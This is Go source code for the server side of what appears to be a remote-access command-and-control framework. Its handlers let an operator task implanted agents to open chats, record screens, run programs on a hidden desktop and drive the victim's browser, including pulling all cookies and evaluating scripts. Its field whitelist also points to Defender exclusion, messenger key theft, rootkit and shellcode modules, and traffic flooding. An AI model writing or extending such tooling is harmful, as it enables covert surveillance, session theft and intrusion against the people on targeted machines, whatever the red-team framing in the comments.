package server

// P2 interaction / media / browser-automation task handlers.
//
// Four endpoints, each with an "op" discriminator:
//   POST /agents/:id/remote_chat        op=open|send|close
//   POST /agents/:id/screen_record      op=start|stop
//   POST /agents/:id/hidden_desktop     op=start|stop
//   POST /agents/:id/browser_automation  op=start|cmd|stop
//
// Every one validates the operator input BEFORE issueAgentTask, so a rejected
// request never leaves a task behind. issueAgentTask -> createTask applies
// tenant scope, RoE, OPSEC, capability, kill-switch, approval, capacity and
// the collaboration lock; dispatchTask records the creation audit and
// broadcasts the task update.

import (
	"bytes"
	"encoding/json"
	"io"
	"net"
	"net/http"
	"strconv"
	"strings"
	"unicode/utf8"

	"github.com/gin-gonic/gin"
	"github.com/r0si/zshell/pkg/protocol"
)

// p2FormKeys is the form-field whitelist read by p2Body when the request is
// not JSON. Nested values (params) travel as a JSON string in the form.
var p2FormKeys = []string{
	"op", "session_id", "text", "lock", "display", "fps", "max_seconds",
	"program", "args", "desktop_id", "executable", "headless", "proxy",
	"method", "params", "format",
	// P3 form fields (fast_search / defender_exclude / credential_purge /
	// telegram_pack / qq_key / qq_decrypt).
	"pattern", "kind", "value", "target", "max_bytes", "process", "dir", "key",
	// P4 form fields (driver_ioctl / driver_unload / rootkit / module).
	"device", "ioctl", "ioctl_code", "input_hex", "output_size", "service", "driver_path",
	"image", "shellcode_b64", "module_id", "export", "args", "data_base64",
	// P5 stress_test form fields.
	"mode", "host", "port", "duration", "workers", "rate", "test_id",
	// Camera / microphone capture selectors (POST /agents/:id/webcam|mic).
	"device_index",
}

// p2Body reads the request body once and returns a flat map. JSON bodies keep
// nested values (params) intact; form bodies supply strings for the known
// keys. The body is restored after reading so form parsing can still see it.
func p2Body(c *gin.Context) map[string]any {
	out := map[string]any{}
	if strings.Contains(c.ContentType(), "application/json") {
		var rawBytes []byte
		if c.Request != nil && c.Request.Body != nil {
			rawBytes, _ = io.ReadAll(io.LimitReader(c.Request.Body, MaxJSONBodySize))
			c.Request.Body = io.NopCloser(bytes.NewReader(rawBytes))
		}
		var top map[string]any
		if err := json.Unmarshal(rawBytes, &top); err == nil {
			out = top
		}
	}
	for _, k := range p2FormKeys {
		if _, exists := out[k]; exists {
			continue
		}
		if v := c.PostForm(k); v != "" {
			out[k] = v
		}
	}
	return out
}

// p2Str returns a trimmed string representation of a body value (string, bool
// or number). Non-scalar values yield "".
func p2Str(body map[string]any, key string) string {
	switch v := body[key].(type) {
	case string:
		return strings.TrimSpace(v)
	case bool:
		return strconv.FormatBool(v)
	case float64:
		if v == float64(int64(v)) {
			return strconv.FormatInt(int64(v), 10)
		}
		return strconv.FormatFloat(v, 'f', -1, 64)
	}
	return ""
}

// p2Text returns a string body value without trimming or coercion.
func p2Text(body map[string]any, key string) string {
	if v, ok := body[key].(string); ok {
		return v
	}
	return ""
}

// p2Bool parses an optional boolean body value (JSON bool, "true"/"false",
// "1"/"0", "yes"/"no"). present=false means the key was absent or empty.
func p2Bool(body map[string]any, key string) (value, present bool, err error) {
	raw, exists := body[key]
	if !exists {
		return false, false, nil
	}
	switch v := raw.(type) {
	case bool:
		return v, true, nil
	case string:
		s := strings.ToLower(strings.TrimSpace(v))
		if s == "" {
			return false, false, nil
		}
		switch s {
		case "true", "1", "yes":
			return true, true, nil
		case "false", "0", "no":
			return false, true, nil
		}
	}
	return false, true, errInvalidP2Bool
}

var errInvalidP2Bool = p2Error("must be true or false")

type p2Error string

func (e p2Error) Error() string { return string(e) }

// p2Int parses an optional integer body value within [min,max]. present=false
// means absent or empty (the caller applies its default).
func p2Int(body map[string]any, key string, min, max int) (value int, present bool, err error) {
	raw, exists := body[key]
	if !exists {
		return 0, false, nil
	}
	var text string
	switch v := raw.(type) {
	case float64:
		if v != float64(int64(v)) {
			return 0, true, p2Error(key + " must be an integer")
		}
		text = strconv.FormatInt(int64(v), 10)
	case string:
		text = strings.TrimSpace(v)
		if text == "" {
			return 0, false, nil
		}
	default:
		return 0, true, p2Error(key + " must be an integer")
	}
	n, convErr := strconv.Atoi(text)
	if convErr != nil {
		return 0, true, p2Error(key + " must be an integer")
	}
	if n < min || n > max {
		return 0, true, p2Error(key + " must be between " + strconv.Itoa(min) + " and " + strconv.Itoa(max))
	}
	return n, true, nil
}

// p2SessionIDOK bounds agent-issued session identifiers. prefix is "chat-" or
// "br-"; the body is alphanumeric/hyphen/underscore and at most 40 characters
// overall. "|" is excluded so a session id can never shift a command field.
func p2SessionIDOK(id, prefix string, maxLen int) bool {
	if !strings.HasPrefix(id, prefix) || len(id) < len(prefix)+1 || len(id) > maxLen {
		return false
	}
	for _, r := range id[len(prefix):] {
		if !(r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '-' || r == '_') {
			return false
		}
	}
	return true
}

// p2TextOK bounds free-form operator text that is displayed on the target:
// valid UTF-8, no NUL, at most maxBytes bytes (chat text is additionally
// limited to 1024 bytes after the agent sanitises whitespace).
func p2TextOK(text string, maxBytes int) bool {
	if !utf8.ValidString(text) || len(text) > maxBytes {
		return false
	}
	return !strings.ContainsRune(text, 0)
}

// p2Dispatch issues, audits and broadcasts the task, or returns nil when the
// server already wrote an error response.
func (s *Server) p2Dispatch(c *gin.Context, agentID string, spec TaskSpec) {
	task := s.issueAgentTask(c, agentID, spec)
	if task == nil {
		return
	}
	s.dispatchTask(c, task, spec.Type, spec.Type)
}

// ── remote_chat ───────────────────────────────────────────────────────────

// POST /agents/:id/remote_chat
// Body: {"op":"open","lock":true|false} | {"op":"send","session_id":"chat-…","text":"…"} |
//
//	{"op":"close","session_id":"chat-…"}
func (s *Server) handleP2RemoteChat(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	switch strings.ToLower(p2Str(body, "op")) {
	case "open", "":
		lock := false
		if v, present, err := p2Bool(body, "lock"); err != nil {
			respondError(c, http.StatusBadRequest, "lock "+err.Error())
			return
		} else if present {
			lock = v
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeRemoteChatOpen, Command: "lock=" + strconv.FormatBool(lock)})
	case "send":
		sessionID := p2Str(body, "session_id")
		if !p2SessionIDOK(sessionID, "chat-", 40) {
			respondError(c, http.StatusBadRequest, "session_id must be a chat-… id returned by remote_chat_open")
			return
		}
		if err := validateCommandArg(sessionID, 40, "session_id"); err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
		text := p2Text(body, "text")
		if strings.TrimSpace(text) == "" {
			respondError(c, http.StatusBadRequest, "text is required")
			return
		}
		if !p2TextOK(text, 1024) {
			respondError(c, http.StatusBadRequest, "text must be valid UTF-8 without NUL and at most 1024 bytes")
			return
		}
		// Text may contain "|" (the agent splits on the first one only), so it
		// is validated here by length/UTF-8 instead of validateCommandArg.
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeRemoteChatSend, Command: sessionID + "|" + text})
	case "close":
		sessionID := p2Str(body, "session_id")
		if !p2SessionIDOK(sessionID, "chat-", 40) {
			respondError(c, http.StatusBadRequest, "session_id must be a chat-… id returned by remote_chat_open")
			return
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeRemoteChatClose, Command: sessionID})
	default:
		respondError(c, http.StatusBadRequest, "op must be open, send or close")
	}
}

// ── screen_record ─────────────────────────────────────────────────────────

// POST /agents/:id/screen_record
// Body: {"op":"start","display":0..8,"fps":1..30,"max_seconds":1..3600} | {"op":"stop"}
func (s *Server) handleP2ScreenRecord(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	switch strings.ToLower(p2Str(body, "op")) {
	case "start", "":
		display, _, err := p2Int(body, "display", 0, 8)
		if err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
		fps, fpsPresent, err := p2Int(body, "fps", 1, 30)
		if err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
		if !fpsPresent {
			fps = 15
		}
		maxSeconds, maxPresent, err := p2Int(body, "max_seconds", 1, 3600)
		if err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
		if !maxPresent {
			maxSeconds = 600
		}
		format := strings.ToLower(p2Str(body, "format"))
		if format == "" {
			format = strings.ToLower(p2Str(body, "fmt"))
		}
		if format != "" && format != "mp4" {
			respondError(c, http.StatusBadRequest, "format must be mp4")
			return
		}
		command := ""
		if display > 0 {
			command = "display=" + strconv.Itoa(display)
		}
		data := "fps=" + strconv.Itoa(fps) + ",max_seconds=" + strconv.Itoa(maxSeconds) + ",fmt=mp4"
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeScreenRecordStart, Command: command, Data: data})
	case "stop":
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeScreenRecordStop})
	default:
		respondError(c, http.StatusBadRequest, "op must be start or stop")
	}
}

// ── hidden_desktop ────────────────────────────────────────────────────────

// p2HiddenProgramOK validates an optional hidden-desktop executable: a single
// path or bare name, no shell metacharacters or quotes.
func p2HiddenProgramOK(program string) bool {
	if len(program) > 1024 {
		return false
	}
	for _, r := range program {
		switch r {
		case '\x00', '\r', '\n', '"', '\'', '|', '&', ';', '<', '>', '%', '^', '`':
			return false
		}
	}
	return true
}

// p2HiddenDesktopIDOK accepts the "hd-N" identifiers the agent issues.
func p2HiddenDesktopIDOK(id string) bool {
	if !strings.HasPrefix(id, "hd-") || len(id) < 4 || len(id) > 24 {
		return false
	}
	for _, r := range id[3:] {
		if !(r >= '0' && r <= '9') {
			return false
		}
	}
	return true
}

// POST /agents/:id/hidden_desktop
// Body: {"op":"start","program":"explorer.exe","args":"..."} | {"op":"stop","desktop_id":"hd-1"}
func (s *Server) handleP2HiddenDesktop(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	switch strings.ToLower(p2Str(body, "op")) {
	case "start", "":
		program := p2Str(body, "program")
		if program == "" {
			program = p2Str(body, "command")
		}
		if !p2HiddenProgramOK(program) {
			respondError(c, http.StatusBadRequest, "program contains invalid characters or is too long")
			return
		}
		args := p2Text(body, "args")
		if len(args) > 4096 || strings.ContainsAny(args, "\x00\r\n") {
			respondError(c, http.StatusBadRequest, "args contains invalid characters or is too long")
			return
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeHiddenDesktopStart, Command: program, Data: strings.TrimSpace(args)})
	case "stop":
		desktopID := p2Str(body, "desktop_id")
		if desktopID == "" {
			desktopID = p2Str(body, "session_id")
		}
		if desktopID != "" && !p2HiddenDesktopIDOK(desktopID) {
			respondError(c, http.StatusBadRequest, "desktop_id must be an hd-N id returned by hidden_desktop_start")
			return
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeHiddenDesktopStop, Command: desktopID})
	default:
		respondError(c, http.StatusBadRequest, "op must be start or stop")
	}
}

// ── browser_automation ────────────────────────────────────────────────────

// p2BrowserMethods mirrors the agent-side CDP whitelist so a disallowed method
// is refused before a task is queued. Keep both lists in sync (pinned by tests
// on each side).
var p2BrowserMethods = map[string]bool{
	"Browser.getVersion":                   true,
	"Page.enable":                          true,
	"Page.navigate":                        true,
	"Page.reload":                          true,
	"Page.captureScreenshot":               true,
	"Page.printToPDF":                      true,
	"Page.getNavigationHistory":            true,
	"Runtime.enable":                       true,
	"Runtime.evaluate":                     true,
	"Input.dispatchKeyEvent":               true,
	"Input.dispatchMouseEvent":             true,
	"Input.insertText":                     true,
	"Network.enable":                       true,
	"Network.getCookies":                   true,
	"Network.getAllCookies":                true,
	"Network.clearBrowserCache":            true,
	"DOM.getDocument":                      true,
	"DOM.querySelector":                    true,
	"DOM.getOuterHTML":                     true,
	"DOM.getBoxModel":                      true,
	"Emulation.setDeviceMetricsOverride":   true,
	"Emulation.clearDeviceMetricsOverride": true,
	"Target.getTargets":                    true,
	"Target.activateTarget":                true,
}

// p2BrowserProxyOK accepts an empty proxy or an optional scheme://host:port.
func p2BrowserProxyOK(proxy string) bool {
	if proxy == "" {
		return true
	}
	if len(proxy) > 512 || strings.ContainsAny(proxy, " \t\r\n\x00\"'`|") {
		return false
	}
	hostPort := proxy
	if i := strings.Index(proxy, "://"); i >= 0 {
		hostPort = proxy[i+3:]
	}
	if strings.ContainsAny(hostPort, "/") {
		return false
	}
	host, port, err := net.SplitHostPort(hostPort)
	if err != nil || host == "" {
		return false
	}
	n, perr := strconv.Atoi(port)
	return perr == nil && n >= 1 && n <= 65535
}

// p2BrowserParams extracts the optional "params" object as compact JSON,
// bounded to 64 KiB. JSON bodies carry an object; form bodies carry a JSON
// string for the same object.
func p2BrowserParams(body map[string]any) (json.RawMessage, bool) {
	raw, exists := body["params"]
	if !exists || raw == nil {
		return nil, true
	}
	var obj map[string]any
	switch v := raw.(type) {
	case string:
		if strings.TrimSpace(v) == "" {
			return nil, true
		}
		if err := json.Unmarshal([]byte(v), &obj); err != nil {
			return nil, false
		}
	case map[string]any:
		obj = v
	default:
		return nil, false
	}
	encoded, err := json.Marshal(obj)
	if err != nil || len(encoded) > 64*1024 {
		return nil, false
	}
	return encoded, true
}

// POST /agents/:id/browser_automation
// Body: {"op":"start","executable":"","headless":false,"proxy":"host:port"} |
//
//	{"op":"cmd","session_id":"br-…","method":"Page.navigate","params":{...}} |
//	{"op":"stop","session_id":"br-…"}
func (s *Server) handleP2BrowserAutomation(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	switch strings.ToLower(p2Str(body, "op")) {
	case "start", "":
		executable := p2Str(body, "executable")
		if executable == "" {
			executable = p2Str(body, "command")
		}
		if len(executable) > 1024 || strings.ContainsAny(executable, "\x00\r\n\"'|&;<>") {
			respondError(c, http.StatusBadRequest, "executable contains invalid characters or is too long")
			return
		}
		headless := false
		if v, present, err := p2Bool(body, "headless"); err != nil {
			respondError(c, http.StatusBadRequest, "headless "+err.Error())
			return
		} else if present {
			headless = v
		}
		proxy := p2Str(body, "proxy")
		if !p2BrowserProxyOK(proxy) {
			respondError(c, http.StatusBadRequest, "proxy must be host:port (optional scheme:// prefix, port 1-65535)")
			return
		}
		data := "headless=" + strconv.FormatBool(headless)
		if proxy != "" {
			data += ",proxy=" + proxy
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeBrowserAutomationStart, Command: executable, Data: data})
	case "cmd":
		sessionID := p2Str(body, "session_id")
		if !p2SessionIDOK(sessionID, "br-", 40) {
			respondError(c, http.StatusBadRequest, "session_id must be a br-… id returned by browser_automation_start")
			return
		}
		method := p2Str(body, "method")
		if !p2BrowserMethods[method] {
			respondError(c, http.StatusBadRequest, "method is not in the browser automation whitelist")
			return
		}
		params, ok := p2BrowserParams(body)
		if !ok {
			respondError(c, http.StatusBadRequest, "params must be a JSON object of at most 64 KiB")
			return
		}
		payload := struct {
			Method string          `json:"method"`
			Params json.RawMessage `json:"params,omitempty"`
		}{Method: method, Params: params}
		encoded, err := json.Marshal(payload)
		if err != nil {
			respondError(c, http.StatusBadRequest, "invalid params")
			return
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeBrowserAutomationCmd, Command: sessionID, Data: string(encoded)})
	case "stop":
		sessionID := p2Str(body, "session_id")
		if !p2SessionIDOK(sessionID, "br-", 40) {
			respondError(c, http.StatusBadRequest, "session_id must be a br-… id returned by browser_automation_start")
			return
		}
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeBrowserAutomationStop, Command: sessionID})
	default:
		respondError(c, http.StatusBadRequest, "op must be start, cmd or stop")
	}
}
